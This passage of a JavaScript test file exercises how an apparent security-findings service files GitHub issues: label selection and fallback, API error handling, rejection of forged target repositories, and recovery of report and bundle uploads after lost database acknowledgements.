        assert.equal(url, `https://api.github.com/repos/o/r/labels/${encodeURIComponent(name)}`, 'label names stay in one encoded path segment')
        labelReads.push(name)
        return available.includes(name) ? jsonResponse({ name }) : jsonResponse({}, 404)
      }
      if (url.endsWith('/issues/88')) return jsonResponse({ number: 88 })
      assert.equal(init.method, 'POST')
      assert.equal(url, 'https://api.github.com/repos/o/r/issues', 'no label-creation side effects')
      writes.push(JSON.parse(init.body))
      return jsonResponse({ number: 88 }, 201)
    })
    const issueContext = { ...context, findingId: 'sec' }
    const preview = await send('GET', `${path}?${new URLSearchParams(issueContext)}`, cookie)
    assert.equal(preview.statusCode, 200)
    assert.deepEqual(JSON.parse(preview.body), { mode: 'api', labels: available })
    assert.deepEqual(labelReads, requested, 'check every distinct requested name')
    const created = await upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ ...issueContext, title: 'Security finding', body: 'Description' }))
    assert.equal(created.statusCode, 201)
    assert.deepEqual(writes, [{ title: 'Security finding', body: 'Description', labels: available }])
    assert.deepEqual(labelReads, [...requested, ...requested], 'POST revalidates labels instead of trusting the preview')
    assert.equal((await db.getManagedIssue('sec')).issueUrl, 'https://github.com/o/r/issues/88')
  })
}

for (const [available, labels, reads] of [
  [[], [], ['dependencies', 'deps']],
  [['deps'], ['deps'], ['dependencies', 'deps']],
  [['dependencies'], ['dependencies'], ['dependencies']],
  [['dependencies', 'deps'], ['dependencies'], ['dependencies']],
]) {
  test(`an issue on an advisory takes dependencies, else deps: ${available.join(', ') || '(neither)'}`, async t => {
    const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
    cfg.githubNewIssueLabels = ''
    await store.put(fx.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
      { id: 'advised', advisory: { url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', package: 'x' } },
      { id: 'unlinked', advisory: { package: 'x' } },
    ] })))
    const labelReads = []
    const fetchImpl = (url, init) => {
      assert.equal(init.method, 'GET')
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      const name = decodeURIComponent(new URL(url).pathname.split('/labels/')[1])
      if (name === 'deepview') return jsonResponse({ name })
      labelReads.push(name)
      return available.includes(name) ? jsonResponse({ name }) : jsonResponse({}, 404)
    }
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'advised' }, fetchImpl)
    assert.equal(prepared.mode, 'api')
    assert.deepEqual(prepared.labels, ['deepview', ...labels])
    assert.deepEqual(labelReads, reads, 'deps is read only where dependencies is missing')
    // The form is handed both, GitHub setting those the repository has.
    assert.deepEqual((await prepareGithubIssue(config, db, store, session, team.id, { ...context, findingId: 'advised' }, () => assert.fail('must not fetch'))).labels,
      ['deepview', 'dependencies', 'deps'])
    labelReads.length = 0
    const unlinked = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'unlinked' }, fetchImpl)
    assert.deepEqual(unlinked.labels, ['deepview'], 'an advisory without a link is no dependency issue')
    assert.deepEqual(labelReads, [])
  })
}

for (const [available, labels] of [[[], []], [['dos'], ['dos']], [['DoS'], ['DoS']], [['DOS'], ['DOS']]]) {
  test(`an issue on a finding of denial of service alone takes the repository's DoS label as it spells it: ${available.join(', ') || '(none)'}`, async t => {
    const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
    cfg.githubNewIssueLabels = ''
    await store.put(fx.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
      { id: 'dos', file: 'src/a.js', dosOnly: true }, { id: 'not', file: 'src/a.js', dosOnly: false }, { id: 'unstamped', file: 'src/a.js' },
    ] })))
    const labelReads = []
    const fetchImpl = (url, init) => {
      assert.equal(init.method, 'GET')
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      const name = decodeURIComponent(new URL(url).pathname.split('/labels/')[1])
      if (name === 'deepview') return jsonResponse({ name })
      labelReads.push(name)
      // As GitHub, whatever the case asked for.
      const found = available.find(label => label.toLowerCase() === name.toLowerCase())
      return found ? jsonResponse({ name: found }) : jsonResponse({}, 404)
    }
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'dos' }, fetchImpl)
    assert.equal(prepared.mode, 'api')
    assert.deepEqual(prepared.labels, ['deepview', ...labels])
    assert.deepEqual(labelReads, ['DoS'])
    const writes = []
    await createGithubIssue(prepared, { title: 'Stalls', body: '' }, (url, init) => {
      if (init.method === 'POST') writes.push(JSON.parse(init.body).labels)
      return jsonResponse({ number: 5 }, init.method === 'POST' ? 201 : 200)
    })
    assert.deepEqual(writes, [['deepview', ...labels]])
    assert.deepEqual((await prepareGithubIssue(config, db, store, session, team.id, { ...context, findingId: 'dos' }, () => assert.fail('must not fetch'))).labels,
      ['deepview', 'DoS'])
    for (const findingId of ['not', 'unstamped']) {
      labelReads.length = 0
      assert.deepEqual((await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId }, fetchImpl)).labels, ['deepview'], findingId)
      assert.deepEqual(labelReads, [], findingId)
    }
  })
}

test('a configured dependencies label is asked for apart from the advisory choice, each name read once', async t => {
  const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
  await store.put(fx.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
    { id: 'advised', advisory: { url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc' } },
  ] })))
  for (const [configured, available, labels, reads] of [
    ['deps', ['dependencies', 'deps'], ['dependencies', 'deps'], ['dependencies', 'deps']],
    ['deps', ['deps'], ['deps'], ['dependencies', 'deps']],
    ['deps', [], [], ['dependencies', 'deps']],
    ['Dependencies', ['dependencies', 'deps'], ['dependencies'], ['dependencies']],
    ['Dependencies', ['deps'], ['deps'], ['dependencies', 'deps']],
  ]) {
    cfg.githubNewIssueLabels = configured
    const labelReads = []
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'advised' }, url => {
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      const name = decodeURIComponent(new URL(url).pathname.split('/labels/')[1])
      if (name === 'deepview') return jsonResponse({}, 404)
      labelReads.push(name)
      return available.includes(name.toLowerCase()) ? jsonResponse({ name }) : jsonResponse({}, 404)
    })
    assert.deepEqual(prepared.labels, labels, `${configured} with ${available.join(', ') || 'neither'}`)
    assert.deepEqual(labelReads, reads, `${configured} with ${available.join(', ') || 'neither'}`)
  }
})

for (const [labels, applied] of [
  [undefined, ['deepview', 'security', 'custom']],
  [['custom', 'deepview'], ['deepview', 'custom']],
  [['security', 'not-proposed', 'Custom'], ['security']],
  [[], []],
]) {
  test(`issue creation sets only the proposed labels kept checked: ${JSON.stringify(labels)}`, async t => {
    const { db, store, team, session, cfg, context } = await issueFixture(t)
    cfg.githubNewIssueLabels = 'custom'
    const writes = []
    const fetchImpl = (url, init) => {
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      if (init.method === 'GET') return url.includes('/labels/') ? jsonResponse({}) : jsonResponse({}, 404)
      writes.push(JSON.parse(init.body)); return jsonResponse({ number: 41 }, 201)
    }
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'sec' }, fetchImpl)
    assert.deepEqual(prepared.labels, ['deepview', 'security', 'custom'])
    const created = await createGithubIssue(prepared, { title: 'Title', body: 'Body', ...(labels ? { labels } : {}) }, fetchImpl)
    assert.deepEqual(writes, [{ title: 'Title', body: 'Body', labels: applied }], 'never a label not proposed, so none is created')
    assert.deepEqual(created.issue.labels, applied)
  })
}

test('issue creation rejects malformed labels before any claim or write', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const fetchImpl = (url, init) => {
    assert.equal(init.method, 'GET', 'no issue is written')
    return url.endsWith('/installation') ? jsonResponse({ permissions: { issues: 'write' } }) : jsonResponse({})
  }
  const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'sec' }, fetchImpl)
  for (const labels of ['deepview', null, [1], [['deepview']], Array.from({ length: 101 }, () => 'deepview')]) {
    await assert.rejects(createGithubIssue(prepared, { title: 'Title', body: 'Body', labels }, fetchImpl), /bad-issue/u, JSON.stringify(labels).slice(0, 40))
  }
  assert.equal(await db.getManagedIssue('sec'), null)
})

for (const status of [401, 403, 429, 503]) {
  test(`optional label lookup preserves ${status} failures instead of treating them as missing`, async t => {
    const { db, store, team, session, cfg, context } = await issueFixture(t)
    const lookup = prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'sec' }, (url, init) => {
      assert.equal(init.method, 'GET', 'label validation cannot create an issue')
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      if (url.endsWith('/labels/deepview')) return jsonResponse({ name: 'deepview' })
      assert.ok(url.endsWith('/labels/security'))
      return jsonResponse({}, status)
    })
    if (status === 401) assert.equal((await lookup).mode, 'authorize')
    else await assert.rejects(lookup, /github-unavailable/u)
    assert.equal(await db.getManagedIssue('sec'), null)
  })
}

test('issue targets are bound to the finding/report rather than any repository in the team', async t => {
  const { db, store, fx, team, cfg, context } = await issueFixture(t)
  await db.setTeamRepo(team.id, 8, null)
  // The managed assignment remains o/r despite client-like fallback fields and
  // an embedded report header naming another repository in the same team.
  await store.put(context.reportId, Buffer.from(JSON.stringify({ source: 'native', repo: { github: 'o/other' },
    findings: [{ id: 'own', file: 'src/a.js', _repoFallback: 'o/other' }] })))
  const { send, upload } = bundleHarness(db, cfg, store)
  const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
  const targets = []
  t.mock.method(globalThis, 'fetch', (url, init) => {
    targets.push(url)
    assert.ok(url.startsWith('https://api.github.com/repos/o/r/'))
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    return jsonResponse(init.method === 'POST' ? { number: 95 } : {}, init.method === 'POST' ? 201 : 200)
  })
  const forged = { ...context, repository: 'o/other' }
  for (const response of [await send('GET', `${path}?${new URLSearchParams(forged)}`, cookie),
    await upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ ...forged, title: 'Wrong repository', body: '' }))]) {
    assert.equal(response.statusCode, 400)
    assert.deepEqual(JSON.parse(response.body), { error: 'bad-issue-repository' })
  }
  assert.deepEqual(targets, [], 'reject before installation, label, or issue API requests')
  assert.equal(await db.getManagedIssue('own'), null, 'forged target cannot reserve the global finding ID')
  const response = await upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ ...context, repository: 'O/R', title: 'Correct repository', body: '' }))
  assert.equal(response.statusCode, 201)
  assert.equal(JSON.parse(response.body).url, 'https://github.com/o/r/issues/95')
  assert.equal((await db.getManagedIssue('own')).repoId, 7)
})

for (const linked of [false, true]) {
  test(`finding-specific upstream repository ${linked ? 'can create when linked to the team' : 'uses the form outside the team'}`, async t => {
    const { db, store, team, session, cfg, context } = await issueFixture(t)
    if (linked) await db.setTeamRepo(team.id, 8, null)
    await store.put(context.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
      { id: 'own', file: 'node_modules/pkg/a.js', repo: { github: 'https://github.com/O/Other.git/tree/main' } },
    ] })))
    const calls = []
    const fetchImpl = (url, init) => {
      calls.push(url)
      assert.ok(url.startsWith('https://api.github.com/repos/O/Other/'))
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      return jsonResponse(init.method === 'POST' ? { number: 96 } : {}, init.method === 'POST' ? 201 : 200)
    }
    await assert.rejects(prepareGithubIssue(cfg, db, store, session, team.id, context, fetchImpl), /bad-issue-repository/u)
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, repository: 'o/other' }, fetchImpl)
    assert.equal(prepared.mode, linked ? 'api' : 'form')
    if (linked) {
      const result = await createGithubIssue(prepared, { title: 'Upstream finding', body: '' }, fetchImpl)
      assert.equal(result.url, 'https://github.com/O/Other/issues/96')
      assert.equal((await db.getManagedIssue('own')).repoId, 8)
    } else {
      assert.deepEqual(calls, [])
      assert.equal(await db.getManagedIssue('own'), null)
    }
  })
}

// One on an advisory naming the advised package's repository as its own
// `repo`, which is no repository of the project's: it is filed in the
// report's (common/finding-repo.js).
test('a finding naming the advised package\'s repository is filed in the report\'s repository', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  await store.put(context.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
    { id: 'own', file: 'package.json', repo: { github: 'https://github.com/expressjs/body-parser.git' },
      package: { npm: { name: 'express', version: '4.18.0' } }, advisory: { package: 'body-parser', url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc' } },
  ] })))
  const fetchImpl = (url, init) => {
    assert.ok(url.startsWith('https://api.github.com/repos/o/r/'), url)
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    return jsonResponse(init.method === 'POST' ? { number: 97 } : {}, init.method === 'POST' ? 201 : 200)
  }
  await assert.rejects(prepareGithubIssue(cfg, db, store, session, team.id, { ...context, repository: 'expressjs/body-parser' }, fetchImpl), /bad-issue-repository/u)
  const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, context, fetchImpl)
  assert.equal(prepared.mode, 'api')
  const result = await createGithubIssue(prepared, { title: 'Advisory finding', body: '' }, fetchImpl)
  assert.equal(result.url, 'https://github.com/o/r/issues/97')
})

test('an unsupported explicit finding repository cannot be replaced with the report assignment', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  await store.put(context.reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
    { id: 'own', file: 'src/a.js', repo: { github: 'https://gitlab.com/o/other' } },
  ] })))
  await assert.rejects(prepareGithubIssue(cfg, db, store, session, team.id, context, () => assert.fail('no upstream call')), /bad-issue-repository/u)
  assert.equal(await db.getManagedIssue('own'), null)
})

test('POST label preflight failures explicitly report no GitHub write and can be retried', async t => {
  const { db, store, fx, team, cfg, context } = await issueFixture(t)
  const { upload } = bundleHarness(db, cfg, store)
  const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
  const body = JSON.stringify({ ...context, title: 'Retry preflight', body: '' })
  let labelsAvailable = false, writes = 0
  t.mock.method(globalThis, 'fetch', (url, init) => {
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    if (url.includes('/labels/')) return jsonResponse({}, labelsAvailable ? 200 : 503)
    if (init.method === 'POST') { writes++; return jsonResponse({ number: 97 }, 201) }
    return jsonResponse({ number: 97 })
  })
  const failed = await upload(path, cookie, fx.bobSess.csrfToken, body)
  assert.equal(failed.statusCode, 502)
  assert.deepEqual(JSON.parse(failed.body), { error: 'github-unavailable' })
  assert.equal(await db.getManagedIssue('own'), null)
  assert.equal(writes, 0)
  labelsAvailable = true
  const retried = await upload(path, cookie, fx.bobSess.csrfToken, body)
  assert.equal(retried.statusCode, 201)
  assert.equal(JSON.parse(retried.body).url, 'https://github.com/o/r/issues/97')
  assert.equal(writes, 1)
})

test('report upload reconciliation retains a committed file after acknowledgement loss', async t => {
  const f = await managerContentFixture(t)
  const before = f.reportStore.map.size
  const insert = f.db.insertOrReuseReport.bind(f.db)
  t.mock.method(f.db, 'insertOrReuseReport', async (...args) => { await insert(...args); throw new Error('lost commit acknowledgement') })
  const response = await f.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, '{"findings":[]}')
  assert.equal(response.statusCode, 201)
  const { id } = JSON.parse(response.body)
  assert.equal((await f.reportStore.get(id)).toString(), '{"findings":[]}')
  assert.equal(f.reportStore.map.size, before + 1)
})

test('uncertain report upload retains bytes while database reconciliation is unavailable', async t => {
  const f = await managerContentFixture(t)
  const before = f.reportStore.map.size
  const original = new Error('connection lost'), reconciliation = new Error('still unavailable')
  const warning = t.mock.method(console, 'warn', () => {})
  t.mock.method(f.db, 'insertOrReuseReport', () => { throw original })
  t.mock.method(f.db, 'resolveReportUpload', () => { throw reconciliation })
  const response = await f.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, '{"findings":[]}')
  assert.equal(response.statusCode, 500)
  assert.equal(f.reportStore.map.size, before + 1)
  assert.deepEqual(warning.mock.calls.at(-1).arguments[1].errors, [original, reconciliation])
})

test('bundle upload reconciliation retains a committed file after acknowledgement loss', async t => {
  const f = await managerContentFixture(t)
  const archive = fakeBlobStore(), maps = fakeBlobStore()
  const harness = bundleHarness(f.db, config, f.reportStore, createBundleStore(archive, maps))
  const insert = f.db.insertBundle.bind(f.db)
  t.mock.method(f.db, 'insertBundle', async (...args) => { await insert(...args); throw new Error('lost commit acknowledgement') })
  const body = Buffer.from('{"version":3,"sources":["a.js"],"sourcesContent":["secret source"],"mappings":""}')
  const response = await harness.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, body,
    { 'x-repo-id': '7', 'x-bundle-filename': 'source.map' })
  assert.equal(response.statusCode, 201)
  assert.equal(JSON.parse(response.body).byteSize, body.length)
  assert.equal(JSON.parse(response.body).deduped, undefined)
  const { id } = JSON.parse(response.body)
  assert.ok(await f.db.getBundle(id))
  assert.ok(await maps.get(id), 'the committed file must not be deleted as a failed candidate')
})

test('uncertain bundle upload preserves bytes and both errors if reconciliation fails', async t => {
  const f = await managerContentFixture(t)
  const archive = fakeBlobStore(), maps = fakeBlobStore()
  const harness = bundleHarness(f.db, config, f.reportStore, createBundleStore(archive, maps))
  const original = new Error('connection lost'), reconciliation = new Error('still unavailable')
  const warning = t.mock.method(console, 'warn', () => {})
  t.mock.method(f.db, 'insertBundle', () => { throw original })
  t.mock.method(f.db, 'resolveBundleUpload', () => { throw reconciliation })
  const response = await harness.upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, 'private bundle bytes',
    { 'x-repo-id': '7', 'x-bundle-filename': 'source.stasis.code.br' })
  assert.equal(response.statusCode, 500)
  assert.equal(archive.map.size, 1)
  assert.deepEqual(warning.mock.calls.at(-1).arguments[1].errors, [original, reconciliation])
})
